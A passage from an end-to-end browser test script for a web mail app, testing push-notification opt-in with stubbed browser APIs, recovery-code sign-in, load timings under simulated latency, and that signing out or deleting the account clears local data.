  await w.sees('.opt', 'Good for 14 more days');
  await until(async () => /^[0-9a-z]{4}-/.test(await w.words('.invites code')), 'no second link');
  await w.click('.opt button', 'Take back');
  await w.click('.question .push', 'Take back');
  await w.gone('.opt', 'Good for 14 more days');
  await w.click('.takes-back');
  await w.click('.question .push', 'Take back');
  await w.sees('.makes', 'Make a link');
  same((await page.evaluate(() => fetch('/api/invites').then((r) => r.json()))).map((i) => i.joined?.name), ['Ben Carter'], 'what is left of them');
  await picture(page, 'invited');
  await w.key('Escape', 'Escape');
});

group = 7;
await step('notifications: the browser is asked for nothing before a yes; on, on for the next session as well, off, and gone with signing out', async () => {
  const { page: p, w: h, context } = await person();
  // The browser's part, which the browser of a test has not: what it remembers is in a cookie, which signing out leaves alone.
  await context.addInitScript(() => {
    const kept = () => JSON.parse(decodeURIComponent(document.cookie.match(/push=([^;]*)/)?.[1] ?? '%7B%7D'));
    const keep = (more) => (document.cookie = `push=${encodeURIComponent(JSON.stringify({ ...kept(), ...more }))}; path=/`);
    const made = (endpoint) => ({ endpoint, toJSON: () => ({ endpoint, keys: { p256dh: 'p', auth: 'a' } }), unsubscribe: async () => !!keep({ endpoint: null }) });
    window.asked = 0;
    Object.defineProperty(Notification, 'permission', { get: () => kept().permission ?? 'default' });
    Notification.requestPermission = async () => (keep({ permission: kept().answer }), kept().answer);
    PushManager.prototype.getSubscription = async () => (window.asked++, kept().endpoint ? made(kept().endpoint) : null);
    PushManager.prototype.subscribe = async () => {
      if (kept().broken) throw new DOMException('Registration failed - push service error', 'AbortError');
      keep({ endpoint: `https://push.example/${Math.random()}` });
      return made(kept().endpoint);
    };
    window.pretend = keep;
    window.pretended = kept;
  });
  const enter = () => p.evaluate(() => fetch('/stand-in/enter', { method: 'POST' }).then((r) => r.json())).then((s) => s.device);
  const open = async () => {
    await p.goto(url);
    await h.sees('.lens');
    await p.waitForFunction(() => navigator.serviceWorker.controller);
    await p.waitForTimeout(500);
  };
  const settings = () => h.settings('Notifications');
  const toggle = p.getByRole('switch', { name: 'Notifications on this device' });
  /** It turns at once; the browser and the server have been asked when it can be pressed again. */
  const press = async () => {
    await toggle.click();
    await p.waitForTimeout(60);
    await h.gone('.page.sets .busy');
  };
  const signedUp = async () => (await state()).pushes;
  const pretend = (more) => p.evaluate((more) => void window.pretend(more), more);
  const endpoint = () => p.evaluate(() => window.pretended().endpoint);
  await post('state', { pushKey: 'BKey', pushes: {} });
  await p.goto(url);
  let device = await enter();
  await open();
  await open();
  same(await p.evaluate(() => window.asked), 0, 'asked for notifications nobody wants');
  await settings();
  // Closed without an answer, then a browser that cannot.
  await pretend({ answer: 'default' });
  await press();
  await p.waitForTimeout(300);
  same([await toggle.isEnabled(), await p.locator('.toast.on', { hasText: 'notifications' }).count()], [true, 0], 'after closing the question');
  await pretend({ answer: 'granted', broken: true });
  await press();
  await h.toast('couldn’t turn on notifications');
  same([await toggle.getAttribute('aria-checked'), await signedUp()], ['false', {}], 'after the browser failed');
  await pretend({ broken: false });
  await press();
  await until(async () => (await toggle.getAttribute('aria-checked')) === 'true', 'it is not on');
  const first = await endpoint();
  same(await signedUp(), { [first]: device }, 'signed up');
  // The same session: nothing to say. Another one of the same person: its notifications come here again.
  await post('forget-requests');
  await open();
  same((await state()).requests.filter((r) => r.path === '/api/push').length, 0, 'signed up again for nothing');
  await post('state', { pushes: {} });
  device = await enter();
  await open();
  await until(async () => (await signedUp())[first] === device, 'the new session has no notifications');
  await settings();
  await until(async () => (await toggle.getAttribute('aria-checked')) === 'true', 'it is not on any more');
  await press();
  await until(async () => (await toggle.getAttribute('aria-checked')) === 'false', 'it is not off');
  same([await signedUp(), await endpoint()], [{}, null], 'after switching it off');
  // No, for good: said once, and there is nothing left to press.
  const again = async (more) => {
    await pretend(more);
    await h.settings('Reading');
    await settings();
  };
  await again({ permission: 'default', answer: 'denied' });
  await press();
  await h.toast('Your browser blocks notifications');
  await until(async () => (await toggle.count()) === 0, 'it can be pressed though the browser says no');
  await h.sees('.opt', 'Allow them in its settings for this page');
  await again({ permission: 'granted', answer: 'granted' });
  await press();
  await until(async () => (await toggle.getAttribute('aria-checked')) === 'true', 'it is not on again');
  await h.settings('Envelope account');
  await signOut(h);
  await button('Sign in with a passkey', p).waitFor();
  same(await endpoint(), null, 'the browser still gets them after signing out');
  await post('state', { pushKey: null, pushes: {} });
  await context.close();
});

group = 6;
await step('signed in a while ago: a new recovery code, by Google in a window; and the code itself does', async () => {
  expected = /403/;
  await w.settings('Envelope account');
  const make = async () => {
    await longAgo();
    await w.click('.page.sets .opt button', 'Make a new code');
    await w.click('.question button', 'Make a new code');
    await sure().waitFor();
  };
  const shown = async () => {
    await sure().waitFor({ state: 'detached' });
    const code = page.locator('.once code');
    await until(async () => (await code.count()) > 0 && (await code.innerText()) !== recovery, 'no new code');
    recovery = await code.innerText();
  };
  await make();
  const [popup] = await Promise.all([page.waitForEvent('popup'), sure().getByRole('button', { name: 'Sign in with Google' }).click()]);
  await Promise.all([popup.waitForEvent('close'), popup.getByRole('link', { name: 'Allow' }).click()]);
  await shown();
  await make();
  await sure().getByRole('button', { name: 'Use a recovery code' }).click();
  await sure().getByLabel('Recovery code').fill('AAAAA-BBBBB-CCCCC-DDDDD-EEEEE');
  await sure().getByRole('button', { name: 'Continue' }).click();
  await sure().getByRole('alert').waitFor();
  await sure().getByLabel('Recovery code').fill(recovery);
  await sure().getByRole('button', { name: 'Continue' }).click();
  await shown();
  await w.key('Escape', 'Escape');
});

// ----- how long things take ----------------------------------------------------------------------------------------------------
group = 7;

const times = {};
/** From a press of the mouse until what it opens is on the screen, as the page itself sees it. */
async function timed(p, what, act) {
  await p.evaluate((what) => {
    const text = (css) => document.querySelector(css)?.textContent.trim();
    const seen = (el) => el.getBoundingClientRect().height > 0;
    const shown = () =>
      what.subject
        ? text('.page:not(.writer) h1') === what.subject && [...document.querySelectorAll('.page:not(.writer) .said:not([data-message="-1"]) :is(.text, .framed)')].some((x) => seen(x) && (x.innerText.trim() || x.querySelector('iframe')?.contentDocument?.body?.innerText.trim()))
        : text('#place') === what.folder && [...document.querySelectorAll('.row.letter')].some((r) => r.querySelector('.sub') && seen(r.querySelector('.sub')) && !what.first.includes(r.dataset.key));
    window.shown = new Promise((resolve) => {
      const begin = () => {
        const start = performance.now();
        const look = () => requestAnimationFrame(() => (shown() ? resolve(performance.now() - start) : look()));
        look();
      };
      window.addEventListener('pointerdown', begin, { once: true, capture: true });
    });
  }, what);
  await post('forget-requests');
  await act();
  const late = new Promise((_, no) => setTimeout(() => no(new Error(`never shown: ${JSON.stringify(what)}`)), 15_000));
  return Promise.race([p.evaluate(() => window.shown), late]);
}
/** When a page first showed something; it is told of that a little later. */
const painted = (p) =>
  p.evaluate(
    () =>
      new Promise((r) =>
        new PerformanceObserver((list) => list.getEntriesByName('first-contentful-paint').forEach((e) => r(Math.round(e.startTime)))).observe({ type: 'paint', buffered: true }),
      ),
  );
const middle = (list) => Math.round([...list].sort((a, b) => a - b)[Math.floor(list.length / 2)]);
const LATENCY = 60;

await step(`times, with ${LATENCY} ms to the server and back`, async () => {
  await post('state', { delay: LATENCY });
  const { page: p, w: h, context } = await person();
  const size = (kinds) =>
    p.evaluate(async (kinds) => {
      await document.fonts.ready;
      const sizes = performance.getEntriesByType('resource').filter((r) => new RegExp(kinds).test(new URL(r.name).pathname)).map((r) => r.encodedBodySize);
      return Math.round(sizes.reduce((a, b) => a + b, 0) / 1000);
    }, kinds);
  const all = '\\.(js|css|woff2)$';
  await p.goto(url);
  await button('Sign in with a passkey', p).waitFor();
  times['the page to sign in, first visit'] = { ms: await painted(p), kB: await size(all) };
  await p.evaluate(() => fetch('/stand-in/enter', { method: 'POST' }));
  const there = () =>
    p.evaluate((letter) => new Promise((r) => {
      const look = () => (document.querySelector(letter) ? requestAnimationFrame(() => r(Math.round(performance.now()))) : setTimeout(look, 4));
      look();
    }), LETTER);
  await p.goto(url);
  times['the inbox, first time on this device'] = { ms: await there(), kB: await size(all) };
  await quiet(p);
  await p.waitForTimeout(1500);
  const again = [];
  for (let i = 0; i < 3; i++) {
    await p.reload();
    again.push(await there());
    await p.waitForTimeout(700);
  }
  times['the inbox, again'] = { ms: middle(again) };
  await quiet(p, 5);

  /** Presses on the letter that is so far down among those in sight, with another subject than the last one. */
  let last = '';
  const read = async (from) => {
    const letters = await p.locator(LETTER).evaluateAll((all) => all.map((x, i) => ({ i, y: x.getBoundingClientRect().top, text: x.textContent.trim() })).filter((x) => x.y > 90 && x.y < innerHeight - 90).sort((a, b) => a.y - b.y));
    const one = letters.slice(from).find((x) => x.text !== last);
    last = one.text;
    const ms = await timed(p, { subject: one.text }, () => p.locator(LETTER).nth(one.i).click());
    return { ms, asked: (await commands()).some((c) => c === 'thread' || c === 'load_bodies') };
  };
  // What was read ahead is there however long the server takes. What is asked for besides belongs to the letter before.
  const near = [];
  await post('state', { delay: 2500 });
  for (const n of [1, 3, 0, 4]) near.push(await read(n));
  await post('state', { delay: LATENCY });
  truth(near.every((x) => x.ms < 2000), 'conversations read ahead had to wait for the server');
  times['a conversation read ahead'] = { ms: middle(near.map((x) => x.ms)) };
  // The archive has two more than are read ahead.
  await h.key('Escape');
  await h.place('archive');
  await quiet(p, 5);
  const far = await read(10);
  truth(far.asked, 'all of them were read ahead');
  times['a conversation asked for'] = { ms: Math.round(far.ms) };
  await h.key('Escape');

  const open = async (name, title) => {
    const first = await p.locator('.row.letter').evaluateAll((all) => all.map((r) => r.dataset.key));
    const ms = await timed(p, { folder: title, first }, () => h.click(`.way[data-way=${name}]`));
    await h.rests();
    return { ms, asked: (await commands()).includes('threads') };
  };
  const seen = [];
  for (const [name, title] of [['sent', 'Sent'], ['inbox', 'Inbox'], ['archive', 'Archive'], ['sent', 'Sent'], ['inbox', 'Inbox']]) seen.push(await open(name, title));
  times['a place seen before or read ahead'] = { ms: middle(seen.map((x) => x.ms)) };
  await post('state', { delay: 0 });
  await context.close();
});

await step('a message is read: of all that was read ahead only its own conversation is asked for again', async () => {
  await w.place('inbox');
  await quiet(page, 5);
  await post('forget-requests');
  await page.locator('.row.letter.unread .sub').filter({ visible: true }).nth(1).click();
  await until(async () => (await count(/^set_flags$/)) === 1, 'it was not marked as read');
  await quiet(page, 5);
  const asked = await count(/^(thread|message)$/);
  truth(asked >= 1 && asked <= 2, `conversations asked for: ${asked}`);
});

// ----- going ----------------------------------------------------------------------------------------------------------------------------

const databases = (p = page) => p.evaluate(async () => (await indexedDB.databases()).map((d) => d.name).filter((n) => n.startsWith('envelope-cloud')));

await step('signing out leaves nothing of the mail on the device', async () => {
  truth((await databases()).length > 0, 'nothing was kept on the person’s own device');
  await w.settings('Envelope account');
  await signOut();
  await button('Sign in with a passkey').waitFor();
  same(await databases(), [], 'databases left');
  same(await page.evaluate(() => Object.keys(localStorage).filter((k) => /person/.test(k))), [], 'the person');
  same(await page.evaluate(() => Object.keys(sessionStorage)), [], 'what the tab kept');
  same(await page.evaluate(() => fetch('/api/session').then((r) => r.status)), 401, 'the session');
});

await step('on a shared device nothing is written, and the session ends with the browser', async () => {
  await page.getByRole('switch', { name: /This is my own device/ }).uncheck();
  await page.getByText('Nothing is kept here').waitFor();
  await button('Sign in with a passkey').click();
  await w.open(await nth(1));
  await until(async () => (await w.words(`${PAGE} .said:last-of-type`)).length > 40, 'it does not show');
  await page.waitForTimeout(1500);
  same(await databases(), [], 'databases');
  same(await page.evaluate(() => Object.keys(localStorage).filter((k) => /person/.test(k))), [], 'the person');
  const [cookie] = await context.cookies(url);
  same([cookie.httpOnly, cookie.secure, cookie.sameSite, cookie.expires], [true, true, 'Lax', -1], 'the cookie');
});

await step('the recovery code signs in, too', async () => {
  await w.settings('Envelope account');
  await signOut();
  await button('Use a recovery code').click();
  await page.getByLabel('Recovery code').fill(recovery.toLowerCase().replaceAll('-', ' '));
  await button('Sign in').click();
  await button('Not now').click();
  await nth(4);
});

await step('the account is deleted only when the word is typed', async () => {
  // What the app asks while it is being deleted is refused.
  expected = /401/;
  await w.settings('Envelope account');
  await button('Delete account…').click();
  const now = button('Delete forever');
  truth(await now.isDisabled(), 'it can be pressed at once');
  await page.keyboard.type('delete');
  await now.click();
  await button('Create an account').waitFor();
  same((await state()).people, 1, 'people the server knows');
  same(await databases(), [], 'databases left');
});

await step('a session that opens nothing ends at the page to sign in', async () => {
  expected = /401/;
  await page.evaluate(() => fetch('/stand-in/enter', { method: 'POST' }));
  await page.goto(url);
  await nth(4);
  await post('no-mailbox');
  await button('Create an account').waitFor({ timeout: 20000 });
  same(await page.evaluate(() => fetch('/api/session').then((r) => r.status)), 401, 'the session');
});

for (const problem of problems) console.log(`     ${problem}`);
console.log(`\n${done} ok, ${failed} failed${problems.length ? `, ${problems.length} problems reported by the page` : ''}`);
for (const [what, { ms, kB }] of Object.entries(times)) console.log(`${String(ms).padStart(6)} ms  ${what}${kB ? ` (${kB} kB)` : ''}`);
await browser.close();
server.kill();
process.exit(failed || problems.length ? 1 : 0);
